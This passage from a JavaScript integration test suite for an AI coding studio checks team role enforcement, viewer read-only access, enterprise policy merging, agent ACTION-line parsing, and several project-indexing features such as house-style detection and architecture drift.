    delete process.env.STUDIO_DOCKER_BIN
    return 'detected · up -d via CLI, streamed · friendly message when docker missing'
  })

  // ---------- Phase 3: team roles, subscribe, viewer read-only, enterprise policy ----------
  const T3_ROOT = fs.mkdtempSync(path.join(os.tmpdir(), 'atomic-team-'))
  const OWNER_TOKEN = 'owner-token-t3'
  let t3Proc = null
  let t3Url = ''

  await step('team: owner invites editor+viewer; roles enforced on the control plane', async () => {
    t3Proc = spawn(process.execPath, [path.join(REPO, 'server', 'atomic-workspaced.mjs')], {
      env: {
        ...process.env,
        ELECTRON_RUN_AS_NODE: '1',
        ATOMIC_WS_TOKEN: OWNER_TOKEN,
        ATOMIC_WS_ROOT: T3_ROOT,
        ATOMIC_WS_PORT: '0',
        ATOMIC_WS_SUBSCRIBE_LINK: 'https://pay.atomic.limited/cloud9'
      }
    })
    const port = await new Promise((resolve, reject) => {
      const to = setTimeout(() => reject(new Error('server did not boot')), 8000)
      t3Proc.stdout.on('data', (d) => {
        const m = String(d).match(/listening on [\d.]+:(\d+)/)
        if (m) { clearTimeout(to); resolve(m[1]) }
      })
    })
    t3Url = `http://127.0.0.1:${port}`
    const H = (tok) => ({ 'Content-Type': 'application/json', Authorization: `Bearer ${tok}` })

    // Owner invites bob (editor) and vera (viewer) — tokens returned exactly once.
    const bob = await (await fetch(`${t3Url}/v1/team`, { method: 'POST', headers: H(OWNER_TOKEN), body: JSON.stringify({ name: 'bob', role: 'editor' }) })).json()
    const vera = await (await fetch(`${t3Url}/v1/team`, { method: 'POST', headers: H(OWNER_TOKEN), body: JSON.stringify({ name: 'vera', role: 'viewer' }) })).json()
    if (!bob.token || !vera.token) throw new Error('invite tokens missing')

    // Identities resolve.
    const bobMe = await (await fetch(`${t3Url}/v1/me`, { headers: H(bob.token) })).json()
    // `editor` is a LEGACY name and is now canonicalised to `dev` on write, so members.json
    // converges on one vocabulary. The legacy name still works as input — only the stored value
    // changed. The behavioural assertions below are the ones that matter, and one of them
    // (bobDelete → 403) caught a real privilege escalation on 2026-09-01: the DELETE guard used
    // to read `role === 'editor'`, so a member stored as `dev` walked straight past it.
    if (bobMe.role !== 'dev') throw new Error(`bob role ${bobMe.role}`)

    // Editor can create; viewer cannot; editor cannot delete; viewer can read.
    const created = await (await fetch(`${t3Url}/v1/workspaces`, { method: 'POST', headers: H(bob.token), body: JSON.stringify({ name: 'team-ws', template: 'static-html' }) })).json()
    if (!created.id) throw new Error('editor create failed')
    const veraCreate = await fetch(`${t3Url}/v1/workspaces`, { method: 'POST', headers: H(vera.token), body: JSON.stringify({ name: 'nope' }) })
    if (veraCreate.status !== 403) throw new Error(`viewer create → ${veraCreate.status}`)
    const bobDelete = await fetch(`${t3Url}/v1/workspaces/${created.id}`, { method: 'DELETE', headers: H(bob.token) })
    if (bobDelete.status !== 403) throw new Error(`editor delete → ${bobDelete.status}`)
    const veraList = await fetch(`${t3Url}/v1/workspaces`, { headers: H(vera.token) })
    if (veraList.status !== 200) throw new Error('viewer read failed')
    // Team management is owner-only.
    const bobTeam = await fetch(`${t3Url}/v1/team`, { headers: H(bob.token) })
    if (bobTeam.status !== 403) throw new Error(`editor team access → ${bobTeam.status}`)

    // Revoke bob → token dead.
    await fetch(`${t3Url}/v1/team/bob`, { method: 'DELETE', headers: H(OWNER_TOKEN) })
    const bobAfter = await fetch(`${t3Url}/v1/me`, { headers: H(bob.token) })
    if (bobAfter.status !== 401) throw new Error(`revoked bob → ${bobAfter.status}`)

    // Billing touchpoint: link served, Studio never processes payment.
    const sub = await (await fetch(`${t3Url}/v1/subscribe`, { headers: H(vera.token) })).json()
    if (sub.link !== 'https://pay.atomic.limited/cloud9') throw new Error(JSON.stringify(sub))
    global.__t3 = { vera: vera.token, wsId: created.id }
    return 'invite/roles/revoke/subscribe all enforced'
  })

  await step('team: viewer opens a cloud workspace READ-ONLY through the client', async () => {
    const { vera, wsId } = global.__t3
    wsMod.wsCloudSetup(t3Url)
    keyvault.setApiKey('atomic-cloud', OWNER_TOKEN)
    // Register the workspace locally as the owner, then switch to vera's key.
    const list = await (await fetch(`${t3Url}/v1/workspaces`, { headers: { Authorization: `Bearer ${OWNER_TOKEN}` } })).json()
    const cw = list.find((w) => w.id === wsId)
    // Client-side registry entry mirroring wsCreateCloud's shape:
    keyvault.setApiKey('atomic-cloud', vera)
    const role = await wsMod.wsCloudRole()
    if (role !== 'viewer') throw new Error(`role ${role}`)
    // Open through the client (fake ssh data plane) → policy must be readOnly.
    const res = await wsMod.wsCreateCloud({ name: 'viewer-probe' }).catch(() => null) // viewer cannot create
    if (res && res.ok) throw new Error('viewer created a workspace')
    // Manually register the existing ws (as if synced earlier) and open it.
    const reg = JSON.parse(fs.readFileSync(path.join(app.getPath('userData'), 'workspaces.json'), 'utf8'))
    reg.workspaces.push({ id: cw.id, name: cw.name, kind: 'cloud', cfg: { host: 'byo.fake', user: 'deploy', port: 22, keyPath: '', root: cw.ssh.root }, policy: { confidential: false, allowExport: true, allowedProviders: [] }, cloudUrl: t3Url, createdAt: Date.now(), lastOpened: null, state: 'ready' })
    fs.writeFileSync(path.join(app.getPath('userData'), 'workspaces.json'), JSON.stringify(reg))
    const open = await wsMod.wsOpen(cw.id)
    if (!open.ok) throw new Error(open.error)
    const write = await remoteMod.remoteWrite(`${cw.ssh.root}/index.html`, 'HACKED')
    if (write.ok || !(write.error || '').includes('view-only')) throw new Error(JSON.stringify(write))
    const exec = await remoteMod.remoteExec('ls')
    if (exec.ok || !exec.output.includes('view-only')) throw new Error('viewer exec allowed')
    remoteMod.remoteDisconnect()
    wsMod.stopKeepalive()
    keyvault.setApiKey('atomic-cloud', OWNER_TOKEN)
    t3Proc?.kill()
    return 'viewer: role detected, writes + exec refused with a friendly message'
  })

  await step('enterprise policy: managed file forces confidential + allowlist + export block', async () => {
    const polFile = path.join(WORKDIR, 'enterprise-policy.json')
    fs.writeFileSync(polFile, JSON.stringify({ allowedProviders: ['mock', 'ollama'], enforceConfidential: true, blockExport: true, fraudWebhook: 'https://sec.corp/hook' }))
    process.env.STUDIO_ENTERPRISE_POLICY = polFile
    const policyMod = require(path.join(WORKDIR, 'main', 'policy.js'))
    policyMod.resetPolicyCache()
    const ep = policyMod.enterprisePolicy()
    if (!ep.managed || !ep.enforceConfidential) throw new Error(JSON.stringify(ep))

    const merged = policyMod.applyEnterprisePolicy({ confidential: false, allowExport: true, allowedProviders: ['groq'] })
    if (!merged.confidential || merged.allowExport || JSON.stringify(merged.allowedProviders) !== '["mock","ollama"]' || merged.fraudWebhook !== 'https://sec.corp/hook')
      throw new Error(JSON.stringify(merged))

    // A direct connect gets the company rules regardless of what the user picked.
    const conn = await remoteMod.remoteConnect(
      { host: 'byo.fake', user: 'deploy', port: 22, keyPath: '', root: SERVER_DIR },
      { confidential: false, allowExport: true, allowedProviders: ['groq'] }
    )
    if (!conn.ok) throw new Error(conn.error)
    const live = remoteMod.remotePolicy()
    if (!live.confidential || live.allowExport) throw new Error(JSON.stringify(live))
    remoteMod.remoteDisconnect()
    delete process.env.STUDIO_ENTERPRISE_POLICY
    policyMod.resetPolicyCache()
    return 'managed: confidential forced, export blocked, providers pinned, webhook defaulted'
  })

  await step('parseAction tolerates how weak models really write the line', async () => {
    // Both shapes were observed from a free model and both used to be rejected outright, which made
    // the agent answer "No ACTION line found", the model repeat itself, and the Loop Breaker halt.
    const glued = agent.parseAction("I'll explore the project root to understand the layout.ACTION list_files")
    if (glued.error || glued.tool !== 'list_files') throw new Error(`glued: ${JSON.stringify(glued)}`)

    const tagged = agent.parseAction('Let me look around.\n<tool_call> ACTION list_files </tool_call>')
    if (tagged.error || tagged.tool !== 'list_files') throw new Error(`tagged: ${JSON.stringify(tagged)}`)

    // A well-formed line still wins over an earlier mention inside prose.
    const both = agent.parseAction('I could use ACTION list_files here, but first:\nACTION read_file src/a.ts')
    if (both.error || both.tool !== 'read_file' || both.arg !== 'src/a.ts') throw new Error(`both: ${JSON.stringify(both)}`)

    // An unknown verb is still not an action — the tolerant pass must not execute arbitrary prose.
    const bogus = agent.parseAction('The ACTION verb here is not a tool at all.')
    if (!bogus.error) throw new Error(`bogus parsed as ${JSON.stringify(bogus)}`)

    // Fenced write bodies still parse when the line is glued to a sentence.
    const w = agent.parseAction('Writing it now.ACTION write src/x.ts\n```ts\nconst a = 1\n```')
    if (w.error || w.tool !== 'write' || w.arg !== 'src/x.ts' || w.body !== 'const a = 1')
      throw new Error(`write: ${JSON.stringify(w)}`)
    return 'glued, <tool_call>-wrapped, precedence, unknown-verb and fenced-write all correct'
  })

  // ---------- Wave 1: insight, git supercharge, smart terminal ----------
  await step('project insight: tech-debt radar over the index (oversized/dead/todo/untested)', async () => {
    const insMod = require(path.join(WORKDIR, 'main', 'insight.js'))
    const indexMod = require(path.join(WORKDIR, 'main', 'index-service.js'))
    // Build a fixture with a debt signal: a TODO + a file with no tests.
    fs.writeFileSync(path.join(PROJ, 'src/todo.js'), '// TODO: refactor this\n// FIXME later\nfunction todoFn() {}\nmodule.exports = { todoFn }\n')
    indexMod.buildProjectIndex(PROJ)
    const ins = indexMod.projectInsight(PROJ)
    if (!ins.fileCount || !ins.totalSymbols) throw new Error(JSON.stringify(ins).slice(0, 120))
    if (!ins.debt.some((d) => d.kind === 'todo' && d.path === 'src/todo.js')) throw new Error('TODO not detected')
    if (ins.hasTests) throw new Error('fixture has no tests but hasTests=true')
    if (!ins.debt.some((d) => d.kind === 'untested')) throw new Error('untested signal missing')
    const summary = indexMod.insightSummary(PROJ)
    if (!summary.includes('Files indexed')) throw new Error('summary malformed')
    return `${ins.fileCount} files · ${ins.debt.length} debt signals`
  })

  await step('Project Brain: stack + db schema + env vars + graph + hotspots (no model)', async () => {
    const indexMod = require(path.join(WORKDIR, 'main', 'index-service.js'))
    const bp = path.join(WORKDIR, 'brainproj')
    fs.mkdirSync(path.join(bp, 'src'), { recursive: true })
    fs.mkdirSync(path.join(bp, 'prisma'), { recursive: true })
    fs.writeFileSync(path.join(bp, 'package.json'), JSON.stringify({ name: 'b', dependencies: { react: '^18', express: '^4' } }))
    fs.writeFileSync(path.join(bp, 'prisma/schema.prisma'), 'model User {\n  id Int @id\n}\nmodel Order {\n  id Int @id\n}\n')
    fs.writeFileSync(path.join(bp, '.env.example'), 'FOO=\nBAR=has-a-default\n')
    fs.mkdirSync(path.join(bp, 'src/lib'), { recursive: true })
    fs.writeFileSync(path.join(bp, 'src/lib/db.js'), 'const db = {}\nmodule.exports = { db }\n')
    fs.writeFileSync(path.join(bp, 'src/util.js'), 'function util() { return 1 }\nmodule.exports = { util }\n')
    // config.js uses a relative import, an npm import, AND the '@/' project alias.
    fs.writeFileSync(path.join(bp, 'src/config.js'), "import { db } from '@/lib/db'\nconst React = require('react')\nconst { util } = require('./util')\nconst foo = process.env.FOO\nmodule.exports = { foo, util, React, db }\n")
    fs.writeFileSync(path.join(bp, 'src/server.js'), "const app = require('./config')\nmodule.exports = app\n")
    indexMod.buildProjectIndex(bp)

    // architectureMap: nodes, resolved in-project edges, external deps
    const map = indexMod.architectureMap(bp)
    if (!map.nodes.some((n) => n.path === 'src/config.js')) throw new Error('config node missing')
    if (!map.nodes.some((n) => n.path === 'src/server.js' && n.isEntry)) throw new Error('server should be an entry node')
    if (!map.edges.some((e) => e.from === 'src/config.js' && e.to === 'src/util.js')) throw new Error(`edge config→util missing: ${JSON.stringify(map.edges)}`)
    if (!map.externalDeps.some((d) => d.name === 'react')) throw new Error('react external dep missing')
    // '@/lib/db' is a project alias — must be an EDGE, never an external dep.
    if (!map.edges.some((e) => e.from === 'src/config.js' && e.to === 'src/lib/db.js')) throw new Error(`@/ alias edge missing: ${JSON.stringify(map.edges)}`)
    if (map.externalDeps.some((d) => /^@\//.test(d.name))) throw new Error(`@/ alias wrongly listed as external dep: ${JSON.stringify(map.externalDeps)}`)

    // projectBrain composes it all
    const brain = await indexMod.projectBrain(bp)
    if (!brain.stack.frameworks.includes('React') || !brain.stack.frameworks.includes('Express')) throw new Error(`frameworks: ${JSON.stringify(brain.stack.frameworks)}`)
    const prisma = brain.dbSchema.find((d) => /prisma/.test(d.source))
    if (!prisma || !prisma.models.includes('User') || !prisma.models.includes('Order')) throw new Error(`db schema: ${JSON.stringify(brain.dbSchema)}`)
    const foo = brain.envVars.find((v) => v.name === 'FOO')
    const bar = brain.envVars.find((v) => v.name === 'BAR')
    if (!foo || !foo.declared || !foo.referenced) throw new Error(`FOO env wrong: ${JSON.stringify(brain.envVars)}`)
    if (!bar || !bar.declared || bar.referenced) throw new Error(`BAR should be declared-not-referenced: ${JSON.stringify(brain.envVars)}`)
    if (!brain.entryPoints.some((p) => /server\.js$/.test(p))) throw new Error(`entry points: ${JSON.stringify(brain.entryPoints)}`)
    if (!Array.isArray(brain.hotspots)) throw new Error('hotspots not an array')
    if (typeof brain.generatedAt !== 'number' || brain.partial !== false) throw new Error('generatedAt/partial wrong')
    // Cache HIT: second call returns the same object until the index rebuilds.
    if ((await indexMod.projectBrain(bp)) !== brain) throw new Error('brain not cached')
    // Cache INVALIDATION: touching the index must yield a FRESH brain object.
    while (Date.now() <= brain.generatedAt) { /* ensure the rebuild stamp is strictly newer */ }
    indexMod.refreshIndexedFile(bp, 'src/util.js') // bumps idx.builtAt past generatedAt
    const brain2 = await indexMod.projectBrain(bp)
    if (brain2 === brain) throw new Error('brain cache not invalidated after index rebuild')
    return `React/Express · ${prisma.models.length} models · FOO+BAR env · ${map.edges.length} edges · cache hit+invalidate`
  })

  await step('Team Brain: detects house style (tabs/single/no-semi/default/kebab); mixed → no block', async () => {
    const indexMod = require(path.join(WORKDIR, 'main', 'index-service.js'))
    const hp = path.join(WORKDIR, 'houseproj')
    fs.mkdirSync(path.join(hp, 'src'), { recursive: true })
    // tabs · single quotes · no semicolons · default export · kebab file names
    const f = (fn) => "import x from 'y'\nexport default function " + fn + "() {\n\treturn 'hi'\n}\n"
    fs.writeFileSync(path.join(hp, 'src/my-widget.js'), f('myWidget'))
    fs.writeFileSync(path.join(hp, 'src/data-loader.js'), f('dataLoader'))
    fs.writeFileSync(path.join(hp, 'src/user-card.js'), f('userCard'))
    indexMod.buildProjectIndex(hp)
    const hs = indexMod.detectHouseStyle(hp)
    if (hs.indent !== 'tabs') throw new Error(`indent: ${hs.indent}`)
    if (hs.quotes !== 'single') throw new Error(`quotes: ${hs.quotes}`)
    if (hs.semicolons !== false) throw new Error(`semicolons: ${hs.semicolons}`)
    if (hs.exportStyle !== 'default') throw new Error(`exportStyle: ${hs.exportStyle}`)
    if (hs.fileNaming !== 'kebab') throw new Error(`fileNaming: ${hs.fileNaming}`)
    if (hs.sampledFiles !== 3) throw new Error(`sampled: ${hs.sampledFiles}`)
    const prompt = indexMod.houseStylePrompt(hp)
    if (!/HOUSE STYLE/.test(prompt) || !/tabs/.test(prompt) || !/single quotes/.test(prompt) || !/default exports/.test(prompt)) throw new Error(`prompt: ${prompt}`)
    // Space-indented fixture WITH JSDoc block comments — the " * " lines (1 lead
    // space) must NOT defeat the 2-vs-4 indent classification.
    const sp = path.join(WORKDIR, 'spaceproj')
    fs.mkdirSync(path.join(sp, 'src'), { recursive: true })
    const g = (fn) => '/**\n * A helper.\n */\nexport const ' + fn + ' = () => {\n  const a = 1;\n  const b = 2;\n  const c = 3;\n  return a + b + c;\n}\n'
    fs.writeFileSync(path.join(sp, 'src/alpha.js'), g('alpha'))
    fs.writeFileSync(path.join(sp, 'src/beta.js'), g('beta'))
    fs.writeFileSync(path.join(sp, 'src/gamma.js'), g('gamma'))
    indexMod.buildProjectIndex(sp)
    const hs2 = indexMod.detectHouseStyle(sp)
    if (hs2.indent !== '2-spaces') throw new Error(`space indent not detected past JSDoc: ${hs2.indent}`)
    if (hs2.exportStyle !== 'named') throw new Error(`named export not detected: ${hs2.exportStyle}`)
    if (hs2.semicolons !== true) throw new Error(`semicolons not detected: ${hs2.semicolons}`)
    // A project with no code files yields no house-style block (nothing to enforce).
    const emptyp = path.join(WORKDIR, 'emptyhouse')
    fs.mkdirSync(emptyp, { recursive: true })
    fs.writeFileSync(path.join(emptyp, 'notes.txt'), 'just prose, not code\n')
    indexMod.buildProjectIndex(emptyp)
    if (indexMod.houseStylePrompt(emptyp) !== '') throw new Error('empty project should give no house-style block')
    return `tabs/single/no-semi/default/kebab + 2-space/named/semi (past JSDoc); empty → ''`
  })

  await step('Auto-Context Packs: file-seed pulls imports + importers; query-seed degrades to search', async () => {
    const indexMod = require(path.join(WORKDIR, 'main', 'index-service.js'))
    const bp = path.join(WORKDIR, 'brainproj') // fixture from the Project Brain step (config→util, @/lib/db, server→config)
    indexMod.buildProjectIndex(bp)
    const pack = indexMod.contextPack(bp, 'src/config.js')
    if (pack.seedKind !== 'file') throw new Error('file seed not recognized: ' + pack.seedKind)
    const byPath = Object.fromEntries(pack.files.map((f) => [f.path, f]))
    if (!byPath['src/config.js'] || byPath['src/config.js'].reason !== 'seed' || byPath['src/config.js'].score !== 100) throw new Error('seed missing/wrong')
    if (!byPath['src/util.js'] || byPath['src/util.js'].reason !== 'import') throw new Error('relative import (util) missing: ' + JSON.stringify(pack.files.map((f) => f.path)))
    if (!byPath['src/lib/db.js'] || byPath['src/lib/db.js'].reason !== 'import') throw new Error('@/ alias import (lib/db) missing')
    if (!byPath['src/server.js'] || byPath['src/server.js'].reason !== 'importer') throw new Error('importer (server) missing')
    // An absolute seed normalizes to project-relative and still resolves as a file.
    if (indexMod.contextPack(bp, path.join(bp, 'src/config.js')).seedKind !== 'file') throw new Error('absolute seed not normalized')
    // A free-text seed degrades to a direct file-name/symbol scan (NOT indexSearch,
    // whose import hits could starve real matches).
    const q = indexMod.contextPack(bp, 'util')
    if (q.seedKind !== 'query') throw new Error('query seed misclassified: ' + q.seedKind)
    if (!q.files.some((f) => /util/i.test(f.path))) throw new Error('query did not find util')
    // A query that matches only a SYMBOL (not any path) must still find the file:
    // 'foo' is a symbol in src/config.js whose path contains no "foo".
    const bySymbol = indexMod.contextPack(bp, 'foo')
    if (!bySymbol.files.some((f) => f.path === 'src/config.js')) throw new Error('symbol-only query did not find config.js: ' + JSON.stringify(bySymbol.files.map((f) => f.path)))
    return `file-seed: seed+imports(${Object.keys(byPath).length}) incl @/ alias + importer; query name+symbol scan ok`
  })

  await step('Project Decisions: add/list (newest-first); decisionsPrompt injects; empty → ""', async () => {
    const dec = require(path.join(WORKDIR, 'main', 'decisions.js'))
    const dp = path.join(WORKDIR, 'decproj')
    fs.mkdirSync(dp, { recursive: true })
    dec.addDecision(dp, { title: 'Auth uses JWT, not sessions', detail: 'stateless API' })
    dec.addDecision(dp, { title: 'Prices are records, never charges' })
    const list = dec.listDecisions(dp)
    if (list.length !== 2 || list[0].title !== 'Prices are records, never charges') throw new Error('decisions not newest-first: ' + JSON.stringify(list))
    dec.addDecision(dp, { title: '' }) // titleless is noise → ignored
    if (dec.listDecisions(dp).length !== 2) throw new Error('titleless decision was stored')
    const prompt = dec.decisionsPrompt(dp)
    if (!/PROJECT DECISIONS/.test(prompt) || !/Auth uses JWT/.test(prompt)) throw new Error('decisionsPrompt missing content: ' + prompt)
    if (dec.decisionsPrompt(path.join(WORKDIR, 'nodecisions')) !== '') throw new Error('empty project should yield no decisions block')
    // One corrupt/half-written line must not discard the rest.
    const decFile = path.join(app.getPath('userData'), 'decisions', require('node:crypto').createHash('sha1').update(dp).digest('hex') + '.jsonl')
    fs.appendFileSync(decFile, '{"ts":9,"title":"truncated\n') // a broken line
    dec.addDecision(dp, { title: 'Use PostgreSQL on Hetzner' })
    const after = dec.listDecisions(dp)
    if (!after.some((d) => d.title === 'Use PostgreSQL on Hetzner') || !after.some((d) => d.title === 'Auth uses JWT, not sessions')) throw new Error('a corrupt line discarded valid decisions: ' + JSON.stringify(after.map((d) => d.title)))
    // The agent actually INJECTS decisions into the SYSTEM prompt, BEFORE the protocol
    // (verified via the mock's system-capture hook).
    dec.addDecision(PROJ, { title: 'Never touch the payments table', detail: 'compliance' })
    const sysLog = path.join(WORKDIR, 'system-capture.txt')
    process.env.STUDIO_MOCK_SYSTEM_LOG = sysLog
    try {
      writeScript(['ACTION done\nnoted'])
      events.length = 0
      await agent.startAgent({ projectPath: PROJ, instruction: 'noop', mode: 'build', provider: 'mock', newChat: true }, emit)
    } finally {
      delete process.env.STUDIO_MOCK_SYSTEM_LOG
    }
    const captured = fs.readFileSync(sysLog, 'utf8')
    if (!/PROJECT DECISIONS/.test(captured) || !/Never touch the payments table/.test(captured)) throw new Error('decisions not injected into the agent SYSTEM prompt')
    if (!(captured.indexOf('PROJECT DECISIONS') < captured.indexOf('You are the ATOMIC Studio agent'))) throw new Error('decisions must be injected BEFORE the protocol rules')
    return `2 decisions newest-first; titleless+corrupt-line survived; injected into SYSTEM before protocol`
  })

  await step('Analytics-over-time: same-day snapshots dedupe (replace); list ascending, not reversed', async () => {
    const an = require(path.join(WORKDIR, 'main', 'analytics.js'))
    const ap = path.join(WORKDIR, 'anproj')
    fs.mkdirSync(ap, { recursive: true })
    an.analyticsRecord(ap, { score: 70, debtCount: 3, secrets: null, fileCount: 10, agentRunsDone: 0 })
    an.analyticsRecord(ap, { score: 85, debtCount: 1, secrets: 0, fileCount: 10, agentRunsDone: 2 }) // same day → REPLACES
    const rows = an.analyticsList(ap)
    if (rows.length !== 1) throw new Error('same-day snapshots were not deduped: ' + rows.length)
    if (rows[0].score !== 85 || rows[0].secrets !== 0) throw new Error('dedupe kept the wrong (stale) row: ' + JSON.stringify(rows[0]))
    // A row stamped a different day appends and stays in ascending (time-axis) order.
    const p2 = path.join(WORKDIR, 'anproj2')
    fs.mkdirSync(p2, { recursive: true })
    const file = path.join(app.getPath('userData'), 'analytics', require('node:crypto').createHash('sha1').update(p2).digest('hex') + '.jsonl')
    fs.mkdirSync(path.dirname(file), { recursive: true })
    fs.writeFileSync(file, JSON.stringify({ ts: Date.parse('2020-01-01'), score: 50, debtCount: 5, secrets: null, fileCount: 8, agentRunsDone: 0 }) + '\n')
    an.analyticsRecord(p2, { score: 90, debtCount: 0, secrets: 0, fileCount: 8, agentRunsDone: 1 }) // today → appends
    const two = an.analyticsList(p2)
    if (two.length !== 2) throw new Error('different-day row did not append: ' + two.length)
    if (!(two[0].ts < two[1].ts)) throw new Error('list not ascending (must not be reversed): ' + JSON.stringify(two.map((r) => r.ts)))
    if (two[0].score !== 50 || two[1].score !== 90) throw new Error('order wrong: ' + JSON.stringify(two.map((r) => r.score)))
    return `same-day deduped (kept newest); different day appended; ascending order`
  })

  await step('Architecture Drift: baseline == current → no drift; a new module shows as added', async () => {
    const driftMod = require(path.join(WORKDIR, 'main', 'drift.js'))
    const indexMod = require(path.join(WORKDIR, 'main', 'index-service.js'))
    const dpr = path.join(WORKDIR, 'driftproj')
    fs.mkdirSync(path.join(dpr, 'src'), { recursive: true })
    fs.writeFileSync(path.join(dpr, 'src/a.js'), "const x = require('./b')\nmodule.exports = x\n")
    fs.writeFileSync(path.join(dpr, 'src/b.js'), "const r = require('react')\nmodule.exports = 1\n")
    indexMod.buildProjectIndex(dpr)
    const base = driftMod.saveArchBaseline(dpr)
    if (typeof base.capturedAt !== 'number' || !(base.map.nodes.length >= 2)) throw new Error('baseline malformed: ' + JSON.stringify(base).slice(0, 120))
    let d = driftMod.archDrift(dpr)
    if (!d.hasBaseline) throw new Error('baseline not detected')
    if (d.modules.added.length || d.modules.removed.length || d.edges.added.length || d.edges.removed.length || d.externalDeps.added.length) throw new Error('baseline==current should be no drift: ' + JSON.stringify(d))
    // Add a new module that imports an existing one and a new external dep.
    fs.writeFileSync(path.join(dpr, 'src/c.js'), "const a = require('./a')\nconst axios = require('axios')\nmodule.exports = a\n")
    indexMod.buildProjectIndex(dpr)
    d = driftMod.archDrift(dpr)
    if (!d.modules.added.includes('src/c.js')) throw new Error('new module not detected as drift: ' + JSON.stringify(d.modules))
    if (!d.edges.added.some((e) => e.from === 'src/c.js' && e.to === 'src/a.js')) throw new Error('new edge not detected: ' + JSON.stringify(d.edges.added))
    if (!d.externalDeps.added.includes('axios')) throw new Error('new external dep not detected: ' + JSON.stringify(d.externalDeps))
    if (d.partial !== false) throw new Error('small full-graph baseline should not be flagged partial')
    // Full-graph mode lifts the top-20 external-dep cap so drift is exact: a file
    // importing 25 packages shows all 25 in full mode but only 20 in the capped Live Map.
    const many = 'const p = [' + Array.from({ length: 25 }, (_, i) => `require('pkg${i}')`).join(', ') + ']\nmodule.exports = p\n'
    fs.writeFileSync(path.join(dpr, 'src/many.js'), many)
    indexMod.buildProjectIndex(dpr)
    if (indexMod.architectureMap(dpr).externalDeps.length !== 20) throw new Error('capped map should still cap deps at 20')
    if (!(indexMod.architectureMap(dpr, { full: true }).externalDeps.length > 20)) throw new Error('full map should expose all 25 deps')
    driftMod.saveArchBaseline(dpr) // re-baseline with the 25 deps
    if (driftMod.archDrift(dpr).partial !== false) throw new Error('full-graph baseline with 25 deps should NOT be partial (< MAX_FILES)')
    // extractImports: a >40-import file keeps ALL imports (cap lifted) AND is
    // ORDER-STABLE, so an auto-sorter reordering imports can't cause phantom edge drift.
    const src45 = Array.from({ length: 45 }, (_, i) => `import x${i} from './m${i}'`).join('\n')
    const imps = indexMod.extractImports(src45)
    if (imps.length !== 45) throw new Error('extractImports cap not lifted past 40: ' + imps.length)
    const rev = indexMod.extractImports(src45.split('\n').reverse().join('\n'))
    if (JSON.stringify(imps) !== JSON.stringify(rev)) throw new Error('extractImports is not order-stable (reorder would cause phantom drift)')
    // A project with no baseline → hasBaseline:false, empty diffs.
    const nb = driftMod.archDrift(path.join(WORKDIR, 'nobaseline'))
    if (nb.hasBaseline || nb.modules.added.length) throw new Error('no-baseline project should report hasBaseline:false')
    // diffArch is truly SET-based: a reordered-but-identical map has zero drift.
    const shuffled = {
      nodes: [...base.map.nodes].reverse(),
      edges: [...base.map.edges].reverse(),
      externalDeps: [...base.map.externalDeps].reverse()
    }
    const same = driftMod.diffArch(base.map, shuffled)
    if (same.modules.added.length || same.modules.removed.length || same.edges.added.length || same.edges.removed.length || same.externalDeps.added.length || same.externalDeps.removed.length)
      throw new Error('diffArch is order-sensitive (not set-based): ' + JSON.stringify(same))
    // A truncated/old-shape baseline on disk must NOT crash archDrift.
    const badProj = path.join(WORKDIR, 'badbaseline')
    fs.mkdirSync(path.join(badProj, 'src'), { recursive: true })
    fs.writeFileSync(path.join(badProj, 'src/z.js'), 'module.exports = 1\n')
    indexMod.buildProjectIndex(badProj)
    const bFile = path.join(app.getPath('userData'), 'arch-baseline', require('node:crypto').createHash('sha1').update(badProj).digest('hex') + '.json')
    fs.mkdirSync(path.dirname(bFile), { recursive: true })
    fs.writeFileSync(bFile, JSON.stringify({ capturedAt: 1, map: { nodes: [] } })) // missing edges/externalDeps
    const bad = driftMod.archDrift(badProj) // must not throw
    if (bad.hasBaseline) throw new Error('a malformed baseline should be treated as no baseline, not diffed')
    return `no-drift on baseline; +module/+edge/+dep detected; order-independent; malformed baseline safe`
  })

  await step('Development Replay: foldReplay merges ledger + history + runs, newest-first, STRICTLY per-project', async () => {
    const { foldReplay } = require(path.join(WORKDIR, 'shared', 'replay.js'))
    const P = '/proj/A'
    const events = foldReplay({
      ledger: [{ ts: 100, file: 'src/x.js', why: 'add x', model: 'm' }],
      history: [
        { label: 'A old', file: '/proj/A/a1.js', ts: 200 }, // idx 0 A — a project-B edit sits ABOVE it → UNSAFE to revert
        { label: 'B edit', file: '/proj/B/secret.env', ts: 250 }, // idx 1 B — filtered out (not shown)
        { label: 'A new', file: '/proj/A/a2.js', ts: 300 } // idx 2 A — top of stack → SAFE to revert
      ],
      finished: [
        { runId: 1, instruction: 'build the thing', projectPath: P, mode: 'build', status: 'done', turns: 4, stagedCount: 1, startedAt: 380, endedAt: 400 },
        { runId: 2, instruction: 'other project run', projectPath: '/proj/B', mode: 'build', status: 'done', turns: 2, stagedCount: 0, startedAt: 500, endedAt: 520 }
      ],
      project: P
    })
    const ts = events.map((e) => e.ts)
    for (let i = 1; i < ts.length; i++) if (ts[i] > ts[i - 1]) throw new Error('not newest-first: ' + JSON.stringify(ts))
    // Cross-project leaks excluded (run AND manual change from project B).
    if (events.some((e) => /other project/.test(e.title))) throw new Error('cross-project run leaked')
    if (events.some((e) => e.file && /\/proj\/B\//.test(e.file))) throw new Error("another project's file leaked into the story")
    if (!events.some((e) => e.kind === 'agent-run' && e.title === 'build the thing')) throw new Error('this-project run missing')
    if (!events.some((e) => e.kind === 'ai-edit' && e.file === 'src/x.js')) throw new Error('ledger edit missing')
    // 'A new' is the top of the global stack → revert is cross-project-SAFE (stackIndex set).
    const safeChange = events.find((e) => e.kind === 'change' && e.title === 'A new')
    if (!safeChange || safeChange.stackIndex !== 2) throw new Error('safe change stackIndex wrong (full-array position 2): ' + JSON.stringify(safeChange))
    // 'A old' has a project-B edit above it → reverting would clobber B → NO revert offered.
    const unsafeChange = events.find((e) => e.kind === 'change' && e.title === 'A old')
    if (!unsafeChange || unsafeChange.stackIndex != null) throw new Error('cross-project-unsafe change must NOT offer revert (stackIndex omitted): ' + JSON.stringify(unsafeChange))
    if (events.length !== 4) throw new Error('expected 4 events (2 A changes shown, B run + B change excluded): ' + events.length)
    return `4 events, newest-first; B excluded; safe change reverts, cross-project-unsafe change does not`
  })

  await step('explainer / git-draft / output-explain via mock provider', async () => {
    const insMod = require(path.join(WORKDIR, 'main', 'insight.js'))
    // Personas were removed (each was one sentence appended to the system prompt, and the default
    // was an empty string); this step keeps the three AI helpers that shipped alongside them.
    if (insMod.PERSONAS || insMod.personaSystem) throw new Error('persona registry should be gone')

    // Mock provider deterministic replies for the three AI helpers.
    process.env.STUDIO_MOCK_SCRIPT = SCRIPT_FILE
